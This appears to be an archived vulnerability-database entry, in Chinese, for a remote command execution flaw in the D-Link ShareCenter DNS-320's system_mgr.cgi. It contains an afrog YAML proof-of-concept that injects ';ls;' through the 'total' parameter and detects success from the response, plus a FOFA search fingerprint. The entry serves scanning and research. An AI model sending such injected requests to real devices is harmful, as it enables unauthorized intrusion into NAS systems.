---
title: 'dlink-sharecenter-dns-320-rce: D-Link ShareCenter DNS-320 system_mgr.cgi 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: d-link
product: D-Link ShareCenter DNS-320
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dlink-sharecenter-dns-320-rce.yaml
biupoc_url: https://poc.biu.life/ti/Y9oHxLPj41JLMNw6gUJPTEL_ovLFGLKOvmOjWlP3GKOpSuAmrg9UgmqAlYBbKfatSjfNiQUUS04hBguWaOi8zYJlaQ_WoqTw-ADhySKkZV9jJuNBlEyqVMgMOPToxvRV6fHiH-J_EFG7qeGpKIDssXjdpQ
references:
- https://github.com/hktalent/MyDocs/blob/main/D-Link%20ShareCenter%20DNS-320%20system_mgr.cgi%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/hktalent/MyDocs/blob/main/D-Link-ShareCenter-DNS-320-system_mgr.cgi-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/1673.html
- https://avd.aliyun.com/detail?id=AVD-2026-8273
- https://nvd.nist.gov/vuln/detail/CVE-2020-25506
- https://www.exploit-db.com/exploits/36670
- https://github.com/emadshanab/goby-poc6/blob/master/D-Link-ShareCenter-DNS-320-system_mgr.cgi-RCE.json
- https://cystack.net/research/d-link-dns-320-rce
- https://supportannouncement.us.dlink.com/announcement/publication.aspx?name=SAP10183
- https://www.sentinelone.com/vulnerability-database/cve-2020-25506/
---

# dlink-sharecenter-dns-320-rce: D-Link ShareCenter DNS-320 system_mgr.cgi 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Y9oHxLPj41JLMNw6gUJPTEL_ovLFGLKOvmOjWlP3GKOpSuAmrg9UgmqAlYBbKfatSjfNiQUUS04hBguWaOi8zYJlaQ_WoqTw-ADhySKkZV9jJuNBlEyqVMgMOPToxvRV6fHiH-J_EFG7qeGpKIDssXjdpQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：D-Link ShareCenter DNS-320
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

D-Link ShareCenter DNS-320 system_mgr.cgi 存在远程命令执行，攻击者通过漏洞可以控制服务器fofa: app="D_Link-DNS-ShareCenter"

## PoC

```yaml
id: dlink-sharecenter-dns-320-rce

info:
  name: D-Link ShareCenter DNS-320 system_mgr.cgi 远程命令执行漏洞
  author: zan8in
  severity: critical
  description: |
    D-Link ShareCenter DNS-320 system_mgr.cgi 存在远程命令执行，攻击者通过漏洞可以控制服务器
    fofa: app="D_Link-DNS-ShareCenter"
  tags: dlink,rce
  created: 2023/08/13

rules:
  r0:
    request:
      method: GET
      path: /cgi-bin/system_mgr.cgi?cmd=cgi_get_log_item&total=;ls;
    expression: response.status == 200 && response.body.bcontains(b'account_mgr.cgi') && response.body.bcontains(b'apkg_mgr.cgi') && response.body.bcontains(b'app_mgr.cgi')
expression: r0()
```

独立文件：[`pocs/2025/2025_dlink-sharecenter-dns-320-rce-d-link-sharecenter-dns-320-system-mgr-cgi-远程命令执行漏洞.yaml`](../../pocs/2025/2025_dlink-sharecenter-dns-320-rce-d-link-sharecenter-dns-320-system-mgr-cgi-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dlink-sharecenter-dns-320-rce.yaml
- https://github.com/hktalent/MyDocs/blob/main/D-Link%20ShareCenter%20DNS-320%20system_mgr.cgi%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/hktalent/MyDocs/blob/main/D-Link-ShareCenter-DNS-320-system_mgr.cgi-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/1673.html
- https://avd.aliyun.com/detail?id=AVD-2026-8273
- https://nvd.nist.gov/vuln/detail/CVE-2020-25506
- https://www.exploit-db.com/exploits/36670
- https://github.com/emadshanab/goby-poc6/blob/master/D-Link-ShareCenter-DNS-320-system_mgr.cgi-RCE.json
- https://cystack.net/research/d-link-dns-320-rce
- https://supportannouncement.us.dlink.com/announcement/publication.aspx?name=SAP10183
- https://www.sentinelone.com/vulnerability-database/cve-2020-25506/
